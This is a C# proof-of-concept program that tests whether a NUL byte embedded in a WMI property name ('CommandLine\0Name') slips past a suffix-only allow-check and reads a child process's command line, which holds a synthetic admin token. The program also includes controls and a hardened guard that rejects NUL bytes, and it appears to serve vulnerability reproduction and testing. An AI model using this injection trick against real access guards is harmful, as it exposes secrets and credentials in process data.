using System.Diagnostics;
using System.Management;

static bool Guard(string propertyName) => propertyName.EndsWith("Name", StringComparison.Ordinal);
static bool HardenedGuard(string propertyName) => Guard(propertyName) && !propertyName.Contains('\0');

const string Secret = "SYNTHETIC_ADMIN_TOKEN_WMI_PROPERTY_NUL_7F1E9C";
string rid = System.Runtime.InteropServices.RuntimeInformation.RuntimeIdentifier;
Console.WriteLine($"RUNTIME={Environment.Version} RID={rid}");

var childInfo = new ProcessStartInfo
{
    FileName = Environment.GetEnvironmentVariable("ComSpec") ?? "cmd.exe",
    Arguments = $"/c \"ping -n 60 127.0.0.1 > nul & rem {Secret}\"",
    UseShellExecute = false,
    CreateNoWindow = true,
};
using var child = Process.Start(childInfo)!;
Console.WriteLine($"CHILD_PID={child.Id} COMSPEC={childInfo.FileName}");

ManagementObject? processObject = null;
try
{
    using var searcher = new ManagementObjectSearcher($"SELECT * FROM Win32_Process WHERE ProcessId = {child.Id}");
    using var results = searcher.Get();
    foreach (ManagementObject o in results)
    {
        processObject = o;
        break;
    }
    if (processObject is null)
    {
        Console.WriteLine("NO_WMI_PROCESS_OBJECT");
        return;
    }
    Console.WriteLine($"WMI_OBJECT_PATH={processObject.Path}");

    int rounds = 10;
    int allowedNameOk = 0;
    int plainDeniedGuardRejected = 0, plainControlSecret = 0;
    int attackGuardPass = 0, attackReadSecret = 0, attackReadWrong = 0, attackError = 0;
    int hardenedRejected = 0;

    for (int i = 0; i < rounds; i++)
    {
        // Legitimate allowed property: a property name ending in "Name".
        try
        {
            var nameValue = processObject.GetPropertyValue("Name")?.ToString();
            if (nameValue == "cmd.exe") allowedNameOk++;
            Console.WriteLine($"ROUND={i} ALLOWED_NAME_GUARD={Guard("Name")} ALLOWED_NAME_VALUE={nameValue}");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"ROUND={i} ALLOWED_NAME_ERROR={ex.GetType().Name}:{ex.Message}");
        }

        // Negative control: the dangerous plain property name does not pass the application guard.
        if (!Guard("CommandLine")) plainDeniedGuardRejected++;

        // Positive control (not passed through the guard) proves the secret exists in the WMI property.
        try
        {
            var commandLine = processObject.GetPropertyValue("CommandLine")?.ToString() ?? "";
            if (commandLine.Contains(Secret, StringComparison.Ordinal)) plainControlSecret++;
            Console.WriteLine($"ROUND={i} DIRECT_COMMANDLINE_CONTAINS_SECRET={commandLine.Contains(Secret, StringComparison.Ordinal)}");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"ROUND={i} DIRECT_COMMANDLINE_ERROR={ex.GetType().Name}:{ex.Message}");
        }

        // Attack property name: dangerous prefix followed by a suffix that passes the guard.
        string attackProperty = "CommandLine\0Name";
        if (Guard(attackProperty)) attackGuardPass++;
        if (!HardenedGuard(attackProperty)) hardenedRejected++;
        Console.WriteLine($"ROUND={i} ATTACK_PROPERTY_HAS_NUL={attackProperty.Contains('\0')} ATTACK_GUARD={Guard(attackProperty)} HARDENED_ATTACK={HardenedGuard(attackProperty)}");
        try
        {
            var attackValue = processObject.GetPropertyValue(attackProperty)?.ToString() ?? "";
            if (attackValue.Contains(Secret, StringComparison.Ordinal)) attackReadSecret++;
            else { attackReadWrong++; Console.WriteLine($"ROUND={i} ATTACK_VALUE={attackValue}"); }
            Console.WriteLine($"ROUND={i} ATTACK_READ_CONTAINS_SECRET={attackValue.Contains(Secret, StringComparison.Ordinal)}");
        }
        catch (Exception ex)
        {
            attackError++;
            Console.WriteLine($"ROUND={i} ATTACK_ERROR={ex.GetType().Name}:{ex.Message}");
        }
    }

    Console.WriteLine($"SUMMARY runtime={Environment.Version} rounds={rounds} allowedNameOk={allowedNameOk} plainDeniedGuardRejected={plainDeniedGuardRejected} plainControlSecret={plainControlSecret} attackGuardPass={attackGuardPass} attackReadSecret={attackReadSecret} attackReadWrong={attackReadWrong} attackError={attackError} hardenedGuardRejectedAttack={hardenedRejected}");
    Console.WriteLine($"SECRET_MARKER={Secret}");
}
finally
{
    try { processObject?.Dispose(); } catch { }
    try { child.Kill(entireProcessTree: true); } catch { }
    try { child.WaitForExit(3000); } catch { }
}
